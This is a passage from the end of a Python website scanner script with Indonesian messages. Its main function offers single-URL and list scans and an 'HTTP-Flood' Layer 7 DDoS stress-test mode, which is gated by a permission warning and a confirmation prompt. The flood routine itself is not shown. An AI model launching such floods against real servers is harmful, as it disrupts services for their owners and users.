        if not url.startswith(('http://', 'https://')):
            url = 'https://' + url
        
        print(f"\n{'='*60}")
        print("STRESS TEST MODE (HTTP-FLOOD - LAYER 7)")
        print(f"{'='*60}")
        print(f"⚠️  PERINGATAN: Stress test HTTP-Flood akan mengirim banyak HTTP request ke server!")
        print(f"⚠️  Metode: HTTP-Flood (Layer 7 DDoS simulation)")
        print(f"⚠️  Pastikan Anda memiliki izin untuk melakukan testing ini!")
        print(f"{'='*60}\n")
        
        # Konfirmasi
        try:
            confirm = input("Lanjutkan stress test? (y/N): ").strip().lower()
            if confirm != 'y':
                print("[*] Stress test dibatalkan")
                sys.exit(0)
        except KeyboardInterrupt:
            print("\n[*] Stress test dibatalkan")
            sys.exit(0)
        
        # Jalankan stress test
        stress_result = scanner.stress_test(url, num_requests=args.requests, num_threads=args.threads)
        stress_result['url'] = url  # Tambahkan URL ke result
        
        scanner.print_stress_result(stress_result)
        
        if args.output:
            scanner.save_results([stress_result], args.output)
    elif args.url:
        # Single URL scan
        result = scanner.scan_website(args.url)
        scanner.print_result(result)
        
        if args.output:
            scanner.save_results([result], args.output)
    else:
        # List scan
        scanner.scan_list(args.list, args.output)
        
        # Print summary
        print(f"\n{'='*60}")
        print("SUMMARY")
        print(f"{'='*60}")


if __name__ == '__main__':
    main()

